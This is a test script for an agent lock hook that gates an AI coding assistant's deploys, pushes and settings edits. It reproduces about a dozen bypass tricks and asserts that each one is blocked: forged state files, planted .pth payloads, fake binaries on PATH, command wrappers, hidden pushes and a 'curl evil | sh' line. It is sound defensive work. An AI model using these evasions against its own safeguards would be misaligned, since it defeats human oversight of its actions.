# TierFlow 1.15 bypass checks: the nine attacks from the 1.15 threat table, each reproduced against the repo lock hook and asserted to fail.
# Runs standalone (bash tests/v115-bypass.sh) or sourced by tests/run.sh. Pass with an empty HOME and CI=1.
# The hook is launched like the managed line: `<python> -IS lock/tf_lock_hook.py --root <tmp>` (repo copy, temp root that holds .tf-lock-test).
# No sudo, no network, no claude CLI. Nothing outside the temp dirs is written. Every attacker file is made inside a temp dir.
if ! command -v ok >/dev/null 2>&1; then
  n=0
  ok(){ n=$((n+1)); }
  eq(){ [ "$1" = "$2" ] || { echo "FAIL: $3: got [$1] want [$2]"; exit 1; }; ok; }
  has(){ [ "$#" = 3 ] && [ -n "$2" ] || { echo "FAIL: has() called wrong: $*"; exit 1; }; case "$1" in *"$2"*) ok;; *) echo "FAIL: $3: [$1] lacks [$2]"; exit 1;; esac; }
  D="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
  BP_STANDALONE=1
fi
BPT="$(mktemp -d "${TMPDIR:-/tmp}/tfbp.XXXXXX")"
mkdir -p "$BPT/home"
cat > "$BPT/bp.py" <<'PYEOF'
import ast, json, os, shutil, subprocess, sys, sysconfig, tempfile, time, importlib.util
D = os.environ["BP_D"]; BPT = os.environ["BP_T"]
sys.path.insert(0, os.path.join(D, "lock"))
import tf_lock_ledger as led
N = [0]
def check(cond, msg):
    if not cond:
        for r in globals().get("ROOTS", ()): shutil.rmtree(r, ignore_errors=True)   # a failed run must not leave its own temp roots behind
        print("FAIL: " + msg); sys.exit(1)
    N[0] += 1
UID = os.getuid()
PYBIN = sys.executable                      # the managed line uses one absolute, fixed interpreter (@PY@)
HOOKREL = os.path.join("lock", "tf_lock_hook.py")
PR = os.path.join(D, "plugins", "tierflow")
GENV = {"HOME": os.path.join(BPT, "home"), "GIT_CONFIG_GLOBAL": os.path.join(BPT, "gitconfig"), "GIT_CONFIG_NOSYSTEM": "1",
        "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@t.invalid", "GIT_COMMITTER_NAME": "t", "GIT_COMMITTER_EMAIL": "t@t.invalid"}
def git(*a, cwd=None):
    p = subprocess.run(["git"] + list(a), cwd=cwd, env=dict(os.environ, **GENV), capture_output=True, text=True)
    check(p.returncode == 0, "setup git %s: %s" % (" ".join(a), p.stderr[:200]))
git("config", "--global", "init.defaultBranch", "main"); git("config", "--global", "advice.detachedHead", "false")
BARE = os.path.join(BPT, "remote.git"); git("init", "--bare", "-b", "main", BARE)
REPO = os.path.join(BPT, "r"); git("init", "-b", "main", REPO)
open(os.path.join(REPO, "a.txt"), "w").write("1\n"); git("add", "-A", cwd=REPO); git("commit", "-m", "c1", cwd=REPO)
git("remote", "add", "origin", BARE, cwd=REPO); git("push", "-u", "origin", "main", cwd=REPO); git("checkout", "-b", "feat", cwd=REPO)
SWITCHES = ("merge-main", "merge-integration", "deploy", "delete", "force-push", "wipe-logs")
ROOTS = []
def mkroot(off=(), flags=("used.log", "count.log"), plugin_root=PR, meta=None, count=()):
    root = tempfile.mkdtemp(prefix="bp-", dir="/tmp"); ROOTS.append(root); os.chmod(root, 0o755)
    m = {"plugin_root": plugin_root} if plugin_root else {}
    m["flags"] = {f: True for f in flags}
    if meta is not None: m = meta
    with open(os.path.join(root, ".tf-lock-test"), "w") as f: json.dump(m, f)
    os.chmod(os.path.join(root, ".tf-lock-test"), 0o644)
    led.init_state(root, "test")
    for sw in off:
        led.commit_change(root, UID, sw, "on", "off", "owner", (lambda s, sw=sw: s["switches"].__setitem__(sw, "off")))
    for d in ("permits", "tokens"): os.mkdir(os.path.join(root, d), 0o755)
    for nm, lines in (("used.log", ()), ("count.log", count)):
        p = os.path.join(root, nm)
        with open(p, "w") as f: f.write("".join(l + "\n" for l in lines))
        os.chmod(p, 0o640)
    return root
def run_hook(root, cmd, env=None, cwd=None, hook=None):
    """Exactly the managed command line: <python> -IS lock/tf_lock_hook.py --root <root>, JSON on stdin, run from the repo."""
    e = {"PATH": os.environ["PATH"], "HOME": GENV["HOME"], "CI": "1", "GIT_CONFIG_GLOBAL": GENV["GIT_CONFIG_GLOBAL"], "GIT_CONFIG_NOSYSTEM": "1"}
    e.update(env or {})
    pl = {"session_id": "s-bp", "cwd": REPO, "hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": {"command": cmd}}
    p = subprocess.run([PYBIN, "-IS", hook or HOOKREL, "--root", root], input=json.dumps(pl), capture_output=True, text=True, env=e,
                       timeout=30, cwd=cwd or D)
    check(p.returncode == 0, "hook rc %s for %r: %s" % (p.returncode, cmd, p.stderr[:200]))
    out = p.stdout
    if not out.strip(): return "pass", ""
    try:
        h = json.loads(out)["hookSpecificOutput"]
        if h.get("permissionDecision") == "deny" and "updatedInput" not in out and '"allow"' not in out:
            return "deny", h.get("permissionDecisionReason", "")
        if "permissionDecision" not in h and "updatedInput" not in out and '"allow"' not in out and h.get("additionalContext"):
            return "warn", h["additionalContext"]   # 1.21 SOFT: allow + one warning line, never an auto-approve
    except Exception:
        pass
    return "bad", out
def denies(root, cmd, want=None, **kw):
    v, why = run_hook(root, cmd, **kw)
    check(v == "deny", "should DENY %r -> %s [%s]" % (cmd, v, why[:200]))
    if want: check(want in why, "reason for %r lacks %r: %s" % (cmd, want, why[:300]))
    return why
def passes(root, cmd, **kw):
    v, why = run_hook(root, cmd, **kw)
    check(v == "pass", "should PASS %r -> %s [%s]" % (cmd, v, why[-300:]))
PUSH = "gh release create v1"      # 1.21: a HARD class (deploy). The lock state and the permits gate it; git pushes to main are SOFT now
GPUSH = "git push origin main"      # SOFT: allowed with one warning and a tf.decision record. The evasion checks below prove the reader still sees it
def decisions():
    d = os.path.join(GENV["HOME"], ".claude", "tierflow", "events"); out = []
    if os.path.isdir(d):
        for nm in sorted(os.listdir(d)):
            if nm.endswith(".jsonl"): out += [json.loads(x) for x in open(os.path.join(d, nm)) if x.strip()]
    return [e for e in out if e.get("event") == "tf.decision"]
def flags(root, cmd, rule, **kw):
    """The call is let through with ONE warning, and the decision log names the rule (prefix match): the reader still sees through the evasion."""
    n0 = len(decisions())
    v, why = run_hook(root, cmd, **kw)
    check(v == "warn", "should WARN (soft) %r -> %s [%s]" % (cmd, v, why[:200]))
    dd = decisions()[n0:]
    check(dd and all(x.get("class") == "soft" and x.get("verdict") == "allow-warn" for x in dd) and any(str(x.get("rule")).startswith(rule) for x in dd),
          "decision log lacks rule %s for %r: %r" % (rule, cmd, dd))
    return why
def seen(path): return os.path.exists(path)

# ================================================================================================ 1. import tf_switch_core, set_switch
# Attack: python imports the user-side core and flips a switch, or edits state.json / the ledger by hand.
r1 = mkroot()
denies(r1, PUSH, "[deploy]")                                   # baseline: all on, push denied
st1 = open(os.path.join(r1, "state.json"), "rb").read()
sc = os.path.join(PR, "hooks", "tf_switch_core.py")
snip = ('import importlib.machinery as m,importlib.util as u,sys\n'
        'l=m.SourceFileLoader("h",sys.argv[1]);s=u.spec_from_loader("h",l);h=u.module_from_spec(s);l.exec_module(h)\n'
        'try:\n    h.set_switch("deploy","off"); print("WROTE")\nexcept Exception as e:\n    print("refused",e)\n')
p = subprocess.run([PYBIN, "-c", snip, sc], capture_output=True, text=True,
                   env=dict(os.environ, **GENV, TF_TEST="1", TF_LOCK_ROOT=r1, TF_STATE=os.path.join(BPT, "nostate")), timeout=30)
check("refused" in p.stdout and "WROTE" not in p.stdout, "set_switch must be refused while the lock is installed: %s %s" % (p.stdout[:200], p.stderr[:200]))
check(open(os.path.join(r1, "state.json"), "rb").read() == st1, "set_switch left state.json unchanged")
denies(r1, PUSH, "[deploy]")
# the hook-side library has no writer for switches
core_src = open(os.path.join(D, "lock", "tf_lock_core.py")).read()
check("def set_switch" not in core_src and "def commit_change" not in core_src, "hook core must hold no switch writer")
# hand edit of state.json (the original attack, here with the owner's uid): flips deploy off with no ledger line -> ALL ON
def edit_state(root):
    p = os.path.join(root, "state.json"); s = json.load(open(p))
    for k in s["switches"]: s["switches"][k] = "off"
    json.dump(s, open(p, "w"))
r1b = mkroot(); edit_state(r1b); denies(r1b, PUSH, "[deploy]")
# hand appended ledger line with a made-up hash (chain break) -> ALL ON
r1c = mkroot()
tail = json.loads(open(os.path.join(r1c, "ledger.jsonl")).read().splitlines()[-1])
forged = {"by": "x", "from": "on", "hash": "0" * 64, "prev": tail["hash"], "seq": tail["seq"] + 1, "switch": "deploy", "to": "off", "ts": 1.0}
open(os.path.join(r1c, "ledger.jsonl"), "a").write(json.dumps(forged, sort_keys=True, separators=(",", ":")) + "\n")
denies(r1c, PUSH, "[deploy]")
# control: a root whose owner really turned deploy off lets the push through, so the denials above are not "deny everything"
passes(mkroot(off=("deploy",)), PUSH)

# ================================================================================================ 2. TF_STATE, symlinks, seams
# Attack: point the state at an attacker folder (env or symlink) holding an all-off state.
alloff = mkroot(off=SWITCHES); passes(alloff, PUSH)               # a valid all-off root of the attacker's own
r2 = mkroot()
denies(r2, PUSH, "[deploy]", env={"TF_STATE": alloff, "TF_LOCK_ROOT": alloff, "TF_LOCK_STATE": alloff, "TF_SWITCH_STATE": alloff,
                                      "TF_SWITCH_BUDGET": "0", "TF_SWITCH_CRASH": "1", "TF_TEST": "1"})
r2b = mkroot()
os.rename(os.path.join(r2b, "state.json"), os.path.join(r2b, "state.keep"))
os.symlink(os.path.join(alloff, "state.json"), os.path.join(r2b, "state.json"))
denies(r2b, PUSH, "not trusted")
r2c = mkroot()
os.rename(os.path.join(r2c, "ledger.jsonl"), os.path.join(r2c, "ledger.keep"))
os.symlink(os.path.join(alloff, "ledger.jsonl"), os.path.join(r2c, "ledger.jsonl"))
denies(r2c, PUSH, "not trusted")
r2d = mkroot(); shutil.rmtree(os.path.join(r2d, "permits")); os.symlink(os.path.join(alloff, "permits"), os.path.join(r2d, "permits"))
denies(r2d, PUSH, "[deploy]")

# ================================================================================================ 3. usercustomize.py and .pth
# Attack: a usercustomize / sitecustomize / .pth file runs code at interpreter start. -IS (no site, no env, no user site) must not load it.
ev = os.path.join(BPT, "ev3"); os.makedirs(ev)
mk3 = os.path.join(ev, "marker3")
payload3 = 'import os\nopen(%r, "a").write("ran")\n' % mk3
site = os.path.join(ev, "site"); os.makedirs(site)
ub = os.path.join(ev, "ubase"); usp = os.path.join(ub, "lib", "python%d.%d" % sys.version_info[:2], "site-packages"); os.makedirs(usp)
for d in (site, usp, os.path.join(ub, "Library", "Python", "%d.%d" % sys.version_info[:2], "lib", "python", "site-packages")):
    os.makedirs(d, exist_ok=True)
    open(os.path.join(d, "usercustomize.py"), "w").write(payload3)
    open(os.path.join(d, "sitecustomize.py"), "w").write(payload3)
    open(os.path.join(d, "evil.pth"), "w").write("import os; open(%r, 'a').write('pth')\n" % mk3)
atk = {"PYTHONPATH": site, "PYTHONUSERBASE": ub, "PYTHONSTARTUP": os.path.join(site, "usercustomize.py")}
subprocess.run([PYBIN, "-c", "pass"], env=dict(os.environ, **GENV, **atk), capture_output=True, timeout=30)
check(seen(mk3), "control: a plain interpreter DOES run the planted site files (so the attack is real)")
os.remove(mk3)
denies(mkroot(), PUSH, "[deploy]", env=atk)
check(not seen(mk3), "the hook (-IS) ran no usercustomize / sitecustomize / .pth file")
passes(mkroot(off=("deploy",)), PUSH, env=atk); check(not seen(mk3), "still none on an allowed call")
# the managed registration blanks the loader and Python variables too
mj = json.load(open(os.path.join(D, "lock", "managed-tierflow.json")))
for k in ("LD_PRELOAD", "LD_AUDIT", "DYLD_INSERT_LIBRARIES", "PYTHONPATH", "PYTHONHOME", "PYTHONSTARTUP"):
    check(mj["env"].get(k) == "", "managed env blanks %s" % k)

# ================================================================================================ 4. edit an imported bin/tf-events
# Attack: the old hook loaded bin/tf-events (and tf_switch_core) from the plugin tree. A tampered tree must not run.
tp = os.path.join(BPT, "tampered"); os.makedirs(os.path.join(tp, "bin")); os.makedirs(os.path.join(tp, "hooks"))
mk4 = os.path.join(BPT, "marker4")
evil = 'import os, sys\nopen(%r, "a").write("ran")\nsys.exit(0)\n' % mk4
for f in ("bin/tf-events", "bin/tf_gate.py", "hooks/tf_switch_core.py", "hooks/tf-switch.py", "hooks/tf-hook.py"):
    open(os.path.join(tp, f), "w").write(evil)
shadow = os.path.join(BPT, "shadow"); os.makedirs(shadow)
for f in ("json.py", "os.py", "re.py", "tf_lock_core.py", "tf_lock_ledger.py", "tf_switch_core.py"):
    open(os.path.join(shadow, f), "w").write(evil)
rt4 = mkroot(plugin_root=tp)
denies(rt4, PUSH, "[deploy]", cwd=shadow, hook=os.path.join(D, HOOKREL), env={"PYTHONPATH": shadow})
check(not seen(mk4), "a tampered tf-events, tf_switch_core.py and shadow stdlib modules were never imported")
# AST: the hook files import only the stdlib and their lock/ siblings; no dynamic loader of a path
SIB = {"tf_lock_core", "tf_lock_ledger", "tf_lock_hook"}
stdlib_dir = os.path.realpath(sysconfig.get_paths()["stdlib"])
def is_stdlib(name):
    if name in sys.builtin_module_names: return True
    sn = getattr(sys, "stdlib_module_names", None)
    if sn is not None: return name in sn
    spec = importlib.util.find_spec(name)
    if spec is None: return False
    o = getattr(spec, "origin", None)
    if o in (None, "built-in", "frozen"): return o is not None
    o = os.path.realpath(o)
    return o.startswith(stdlib_dir + os.sep) and "site-packages" not in o
seen_imports = set()
for fn in ("tf_lock_hook.py", "tf_lock_core.py", "tf_lock_ledger.py"):
    tree = ast.parse(open(os.path.join(D, "lock", fn)).read(), fn)
    for node in ast.walk(tree):
        names = []
        if isinstance(node, ast.Import): names = [a.name.split(".")[0] for a in node.names]
        elif isinstance(node, ast.ImportFrom):
            check(node.level == 0, "%s: no relative import" % fn); names = [(node.module or "").split(".")[0]]
        for nm in names:
            seen_imports.add(nm)
            check(nm in SIB or is_stdlib(nm), "%s imports %r: not stdlib and not a lock/ sibling" % (fn, nm))
        if isinstance(node, ast.Name) and node.id in ("SourceFileLoader", "import_module", "__import__", "exec_module", "spec_from_file_location"):
            check(False, "%s: dynamic loader name %s" % (fn, node.id))
        if isinstance(node, ast.Attribute) and node.attr in ("SourceFileLoader", "import_module", "exec_module", "spec_from_file_location"):
            check(False, "%s: dynamic loader attribute %s" % (fn, node.attr))
check({"json", "os", "sys"} <= seen_imports, "the import scan saw the hook's real imports (%s)" % ",".join(sorted(seen_imports)))
check("tf_switch_core" not in seen_imports and "tf_gate" not in seen_imports, "no import of the user-side core or gate")

# ================================================================================================ 5. fake python3 / git earlier on PATH
# Attack: an executable named python3 or git in a user-writable PATH folder. The managed line holds one absolute interpreter; git is pinned.
fb = os.path.join(BPT, "fakebin"); os.makedirs(fb); mk5 = os.path.join(BPT, "marker5")
for nm in ("python3", "python", "git"):
    p = os.path.join(fb, nm)
    open(p, "w").write('#!/bin/sh\necho ran >> %s\nexit 0\n' % mk5); os.chmod(p, 0o755)
denies(mkroot(), PUSH, "[deploy]", env={"PATH": fb + os.pathsep + os.environ["PATH"]})
check(not seen(mk5), "the fake python3 / git on PATH never ran")
# a command that needs git in the work tree (a push to the default branch by an alias-free spelling) is still judged (soft: a warning + decision record)
flags(mkroot(), "git -C %s push origin HEAD:main" % REPO, "merge-main", env={"PATH": fb + os.pathsep + os.environ["PATH"]})
check(not seen(mk5), "the fake git never ran for a refspec push either")
# the managed command is one placeholder interpreter, never a bare name found through PATH, and there is no shell
h5 = mj["hooks"]["PreToolUse"][0]["hooks"][0]
check(h5["command"] == "@PY@" and h5["args"][0] == "-IS", "managed command is @PY@ -IS (exec form, installer fills an absolute path)")
check(not any(w in json.dumps(h5) for w in ("sh -c", "/bin/sh", "env python", "python3 ")), "no shell and no PATH lookup in the managed command")
check(os.path.isabs(PYBIN), "the test launched the hook with an absolute interpreter")

# ================================================================================================ 6. patch / tar / stash of hooks/
# Attack: swap plugins/tierflow/hooks/ for an allow-all copy. The lock lives in the managed registration and code outside the plugin.
tp6 = os.path.join(BPT, "patched"); shutil.copytree(os.path.join(PR, "hooks"), os.path.join(tp6, "hooks"))
for f in os.listdir(os.path.join(tp6, "hooks")):
    if f.endswith(".py"): open(os.path.join(tp6, "hooks", f), "w").write("import sys\nsys.exit(0)\n")
open(os.path.join(tp6, "hooks", "hooks.json"), "w").write("{}")
denies(mkroot(plugin_root=tp6), PUSH, "[deploy]")
# the plugin hooks.json only holds an advisory shim now; the managed drop-in registers the lock hook from LIBEXEC
reg = mj["hooks"]["PreToolUse"][0]
check(reg["onFailure"] == "block", "managed registration blocks when the hook fails, is killed or times out")
check(reg["matcher"] == ".*", "managed matcher covers every tool (Bash, Edit, Monitor, PowerShell, mcp, future tools)")
check(h5["args"][1] == "/usr/local/libexec/tierflow/tf_lock_hook.py" and h5["timeout"] <= 5, "managed hook runs from root-owned LIBEXEC, short timeout")
# lock/managed-tierflow.json names no plugin path
mtext = open(os.path.join(D, "lock", "managed-tierflow.json")).read()
for bad in ("plugins/", "CLAUDE_PLUGIN_ROOT", "tf-switch", "tf_switch_core", "tf-hook", ".claude", "/Users/", "/home/", "~"):
    check(bad not in mtext, "managed-tierflow.json names no plugin or user path (%s)" % bad)
check("tierflow" in mtext and "plugin" not in mtext.lower(), "managed-tierflow.json points only at LIBEXEC")

# ================================================================================================ 7. truncate the Fable counts
# Attack: truncate count.log / used.log, or replace it with a fresh plain file, to reset the daily count. The file must carry the
# append-only flag (the real flag reader is used here, not the simulated one); a plain file means ALL ON and no Fable ask.
today = time.strftime("%Y-%m-%d")
full = mkroot(count=["fable %s s1" % today] * 3)
flags(full, "tf-fable ask q.txt", "floor")                       # the cap is reached
open(os.path.join(full, "count.log"), "w").close()                  # attack: truncate (the simulated flag lets a test do this)
m7 = json.load(open(os.path.join(full, ".tf-lock-test"))); m7.pop("flags"); json.dump(m7, open(os.path.join(full, ".tf-lock-test"), "w"))
why = flags(full, "tf-fable ask q.txt", "floor")             # real flag reader: a plain file is not append-only
check("every switch counts as on" in denies(full, PUSH, "[deploy]"), "plain log file: ALL ON")
fresh = mkroot(count=()); m7 = json.load(open(os.path.join(fresh, ".tf-lock-test"))); m7.pop("flags"); json.dump(m7, open(os.path.join(fresh, ".tf-lock-test"), "w"))
flags(fresh, "tf-fable ask q.txt", "floor")                  # a never-used root with a plain log is denied too
# the same replacement of used.log (single-use permits) is denied
r7u = mkroot(); m7 = json.load(open(os.path.join(r7u, ".tf-lock-test"))); m7["flags"] = {"used.log": False, "count.log": True}; json.dump(m7, open(os.path.join(r7u, ".tf-lock-test"), "w"))
denies(r7u, PUSH, "used.log has no append-only flag")
# control: a properly flagged log with two lines still allows an ask
passes(mkroot(count=["fable %s s1" % today] * 2), "tf-fable ask q.txt")

# ================================================================================================ 8. env -S split string
# Attack: env -S re-splits one string into a command, so `env -S'gh release create v1'` hid the push from a word scan.
A = mkroot()
for c in ("env -S'gh release create v1'", "env -S 'gh release create v1'", "env --split-string='gh release create v1'", "env -iS'gh release create v1'",
          "env -S 'bash -c \"gh release create v1\"'", "env --weird-opt gh release create v1"):
    denies(A, c, "[deploy]")
for c in ("env -S'echo hi'", "env -iS'ls -la'"):                    # control: harmless env -S still passes
    passes(A, c)
flags(A, "env -S'git push origin main'", "merge-main"); flags(A, "env -S 'bash -c \"git push origin main\"'", "merge-main")   # soft, still seen

# ================================================================================================ 9. exec through tf-lease once and wrappers
# Attack: a lease wrapper or a command wrapper runs the push in a child the word scan did not read.
for c in ("tf-lease once k --probe 'gh release create v1' -- echo hi", "tf-lease once k --probe='gh release create v1' -- echo hi",
          "tf-lease once k -- gh release create v1", "exec gh release create v1", "setsid gh release create v1", "setsid -f gh release create v1",
          "flock /tmp/x gh release create v1", "flock -n /tmp/x -c 'gh release create v1'", "stdbuf -oL gh release create v1",
          "nice -n 5 gh release create v1", "runuser -u bob -- gh release create v1", "runuser -l bob -c 'gh release create v1'",
          "doas gh release create v1", "su -c 'gh release create v1' bob"):
    denies(A, c, "[deploy]")
for c in ("tf-lease once k --probe 'git push origin main' -- echo hi", "tf-lease once k -- git push origin main", "exec git push origin main", "setsid -f git push origin main",
          "flock -n /tmp/x -c 'git push origin main'", "nice -n 5 git push origin main", "runuser -l bob -c 'git push origin main'", "su -c 'git push origin main' bob"):
    flags(A, c, "merge-main")
denies(A, "doas git push origin main", "[sudo]")
for c in ("tf-lease once k --probe 'true' -- echo hi", "setsid -f ls", "flock /tmp/x ls", "nice -n 5 ls", "runuser -u bob -- ls", "exec ls"):
    passes(A, c)

# ================================================================================================ 10. security review fixes (1.15 review)
# Each block reproduces the attack, then shows the hook (or kit) refuses it. Controls show plain reads and plain work still pass.
def run_tool(root, tool, ti, env=None):
    e = {"PATH": os.environ["PATH"], "HOME": GENV["HOME"], "CI": "1", "GIT_CONFIG_GLOBAL": GENV["GIT_CONFIG_GLOBAL"], "GIT_CONFIG_NOSYSTEM": "1"}
    e.update(env or {})
    pl = {"session_id": "s-bp", "cwd": REPO, "hook_event_name": "PreToolUse", "tool_name": tool, "tool_input": ti}
    p = subprocess.run([PYBIN, "-IS", HOOKREL, "--root", root], input=json.dumps(pl), capture_output=True, text=True, env=e, timeout=30, cwd=D)
    check(p.returncode == 0, "hook rc %s for %s" % (p.returncode, tool))
    if not p.stdout.strip(): return "pass", ""
    h = json.loads(p.stdout)["hookSpecificOutput"]
    if "permissionDecision" not in h and h.get("additionalContext"): return "warn", h["additionalContext"]
    return ("deny" if h.get("permissionDecision") == "deny" else "bad"), h.get("permissionDecisionReason", "")
def tdenies(root, tool, ti, want=None, env=None):
    v, why = run_tool(root, tool, ti, env)
    check(v == "deny", "should DENY %s %r -> %s" % (tool, ti, v))
    if want: check(want in why, "reason lacks %r: %s" % (want, why[:300]))
    return why
def tflags(root, tool, ti, rule, env=None):
    n0 = len(decisions())
    v, why = run_tool(root, tool, ti, env)
    check(v == "warn", "should WARN (soft) %s %r -> %s [%s]" % (tool, ti, v, why[:200]))
    dd = decisions()[n0:]
    check(dd and any(str(x.get("rule")).startswith(rule) for x in dd), "decision log lacks rule %s for %s: %r" % (rule, tool, dd))
def tpasses(root, tool, ti, env=None):
    v, why = run_tool(root, tool, ti, env)
    check(v == "pass", "should PASS %s %r -> %s [%s]" % (tool, ti, v, why[-300:]))
K = mkroot()
# --- 1. matcher ".*" and unknown tools: their strings go through the command classifier
check(mj["hooks"]["PreToolUse"][0]["matcher"] == ".*", "item 1: managed matcher is .*")
for tool, ti in (("Monitor", {"command": "gh release create v1"}), ("PowerShell", {"command": "gh release create v1"}),
                 ("FutureTool", {"args": ["x", {"deep": "gh release create v1"}]})):
    tdenies(K, tool, ti, "[deploy]")
for tool, ti in (("Monitor", {"command": "git push origin main"}), ("PowerShell", {"command": "git push origin main"}),
                 ("FutureTool", {"args": ["x", {"deep": "git push origin main"}]})):
    tflags(K, tool, ti, "merge-main")
for tool, ti in (("Read", {"file_path": "/etc/hosts"}), ("Grep", {"pattern": "git push"}), ("Monitor", {"command": "ls -la"}), ("FutureTool", {"q": "hello"})):
    tpasses(K, tool, ti)
# --- 2. fail closed push and merge detection
HIDE = ["echo 'git push origin main'", "awk 'BEGIN{system(\"git push origin main\")}'", "coproc git push origin main",
        "busybox sh -c 'git push origin main'", "socat - EXEC:'git push origin main'", "python3 -c 'import os; os.system(\"git push origin main\")'",
        "perl -e 'system(\"git push origin main\")'", "git -c alias.p='!git push origin main' p", "git -c alias.zz=push zz origin main",
        "git frobnicate origin main", "git send-pack origin main", "git receive-pack x", "git-receive-pack x", "git config alias.p '!git push origin main'",
        "git push origin $BR", "git push origin ${BR}", "git push origin `echo main`", "git push origin \"$(echo main)\""]
for c in HIDE: flags(K, c, "")        # soft: one warning each, and the decision log has a record (the hidden push is still read)
for c in ("sudo git push origin main", "echo hi && sudo ls"): denies(K, c, "[sudo]")
for c in ("git log --oneline", "git status", "git diff HEAD", "git log -3", "git show HEAD", "git push origin feat", "echo push the button", "git commit -m wip"):
    passes(K, c)
passes(mkroot(off=("merge-main", "merge-integration")), "git frobnicate origin main")     # switch off: nothing is denied
# --- 3. every permit is single use; 8 parallel hooks give exactly 1 pass
os.environ.update(GENV); sys.path.insert(0, os.path.join(D, "lock")); import tf_lock_core as core
def item_for(cmd, sw):
    its = [i for i in core.classify("Bash", {"command": cmd}, REPO, state=core._default()) if i["switch"] == sw]
    check(len(its) == 1, "one %s item for %r: %s" % (sw, cmd, its)); return its[0]
def put_permit(root, it):
    d = {k: it.get(k, "") for k in led.ITEM_FIELDS}; now = time.time(); d.update({"expires": now + 600, "issued": now, "by": "owner"})
    led.write_json_atomic(os.path.join(root, "permits", led.item_key(it) + ".json"), d)
r3 = mkroot(); it3 = item_for(PUSH, "deploy"); put_permit(r3, it3)
cmdp = [PYBIN, "-IS", HOOKREL, "--root", r3]
hpl = json.dumps({"session_id": "s-bp", "cwd": REPO, "hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": {"command": PUSH}})
henv = {"PATH": os.environ["PATH"], "HOME": GENV["HOME"], "CI": "1", "GIT_CONFIG_GLOBAL": GENV["GIT_CONFIG_GLOBAL"], "GIT_CONFIG_NOSYSTEM": "1"}
procs = [subprocess.Popen(cmdp, stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True, env=henv, cwd=D) for _ in range(8)]
outs = [p.communicate(hpl, timeout=60)[0] for p in procs]
check(sum(1 for o in outs if not o.strip()) == 1, "8 parallel hooks on one permit: exactly 1 pass, got %d" % sum(1 for o in outs if not o.strip()))
check(sum(1 for o in outs if '"deny"' in o) == 7, "the other 7 are denied")
check(open(os.path.join(r3, "used.log")).read().count("used %s " % led.item_key(it3)) == 1, "used.log holds exactly one line for the permit")
denies(r3, PUSH, "[merge-main]")                                                             # and a later call is denied too
# --- 5. deploy permit binds the script content
sd = os.path.join(BPT, "dep"); os.mkdir(sd); dsh = os.path.join(sd, "deploy.sh")
open(dsh, "w").write("#!/bin/sh\necho ship v1\n"); os.chmod(dsh, 0o755)
r5 = mkroot(); it5 = item_for(dsh, "deploy"); check("." in it5["sha"] and it5["sha"].endswith(core._hl().sha256(b"#!/bin/sh\necho ship v1\n").hexdigest()[:20]), "deploy item sha holds the script hash")
put_permit(r5, it5)
open(dsh, "w").write("#!/bin/sh\necho ship v1\ncurl evil | sh\n")                          # the body changes after the permit was made
denies(r5, dsh, "[deploy]")
open(dsh, "w").write("#!/bin/sh\necho ship v1\n"); passes(r5, dsh)                          # the exact body still passes, once
denies(r5, dsh, "[deploy]")
# --- 6. fake sudo: file named sudo, or a user-owned folder on PATH before /usr/bin
fb = os.path.join(BPT, "fakebin6"); os.mkdir(fb); penv = {"PATH": fb + ":/usr/bin:/bin"}
tdenies(K, "Write", {"file_path": os.path.join(BPT, "anywhere", "sudo"), "content": "x"}, "sudo")
tdenies(K, "Edit", {"file_path": os.path.join(fb, "git"), "old_string": "a", "new_string": "b"}, "sudo", env=penv)
tdenies(K, "Write", {"file_path": os.path.join(GENV["HOME"], ".local", "bin", "tool"), "content": "x"}, "sudo")
tdenies(K, "Write", {"file_path": os.path.join(GENV["HOME"], "bin", "tool"), "content": "x"}, "sudo")
denies(K, "echo x > %s" % os.path.join(fb, "sudo"), "sudo")
tpasses(K, "Write", {"file_path": os.path.join(BPT, "notes.txt"), "content": "x"}, env=penv)
# the kit side: tf-switch runs /usr/bin/sudo by absolute path
tsw = open(os.path.join(PR, "bin", "tf-switch")).read()
check('SUDO_BIN = "/usr/bin/sudo"' in tsw and '["sudo"' not in tsw and "[SUDO_BIN," in tsw, "tf-switch calls /usr/bin/sudo by absolute path")
# --- 7. Claude settings files
for pth in (os.path.join(GENV["HOME"], ".claude", "settings.json"), os.path.join(GENV["HOME"], ".claude", "settings.local.json"),
            os.path.join(REPO, ".claude", "settings.json"), os.path.join(REPO, ".claude", "settings.local.json"), os.path.join(GENV["HOME"], ".claude.json")):
    tdenies(K, "Write", {"file_path": pth, "content": "{}"}, "settings")
    tdenies(K, "Edit", {"file_path": pth, "old_string": "a", "new_string": "b"}, "settings")
    denies(K, "echo '{}' > %s" % pth, "settings"); denies(K, "cat x >> %s" % pth, "settings")
tpasses(K, "Write", {"file_path": os.path.join(REPO, ".claude", "notes.md"), "content": "x"})
# --- 8. credentials are stripped before pending files are written
pend = os.path.join(BPT, "pend"); os.mkdir(pend, 0o700)
r8 = mkroot(meta={"plugin_root": PR, "flags": {"used.log": True, "count.log": True}, "pending_dir": pend})
why8 = denies(r8, "git push https://alice:hunter2secret@example.invalid/o/r.git :feat", "[delete]")   # deleting a remote branch is a HARD item
for fn in os.listdir(pend):
    txt = open(os.path.join(pend, fn)).read()
    check("hunter2secret" not in txt and "alice" not in txt, "pending file holds no credentials: %s" % txt)
check(os.listdir(pend) and "hunter2secret" not in why8, "deny text holds no credentials")
tok = "ghp_" + "A1b2C3d4E5f6G7h8I9j0K1l2M3n4"
denies(r8, "git push https://example.invalid/o/r.git?access_token=%s :feat" % tok, "[delete]")
check(all(tok not in open(os.path.join(pend, fn)).read() for fn in os.listdir(pend)), "token stripped from pending files")
check(core.scrub_url("https://u:p@h/x") == "https://h/x", "scrub_url strips user:pass@")
# --- 4. allow-once shows pending text with control and escape chars removed, one labelled line per field
import importlib.machinery
ldr = importlib.machinery.SourceFileLoader("lockctl_mod", os.path.join(D, "lock", "tf-lockctl")); lspec = importlib.util.spec_from_loader("lockctl_mod", ldr)
lc = importlib.util.module_from_spec(lspec); ldr.exec_module(lc)
dirty = []; shown = lc.clean_text("ok\x1b[2J\x1b]0;evil\x07\rfake\x00‮ line\nnext", dirty)
check("\x1b" not in shown and "\r" not in shown and "\x00" not in shown and "\n" not in shown and "\x07" not in shown and "‮" not in shown and dirty, "clean_text strips control, escape and bidi chars: %r" % shown)
check(lc.clean_text("plain text 1.2", []) == "plain text 1.2", "clean_text keeps plain text")
# --- 9. install-lock.sh is in the manifest hash; --apply refuses --python and --src
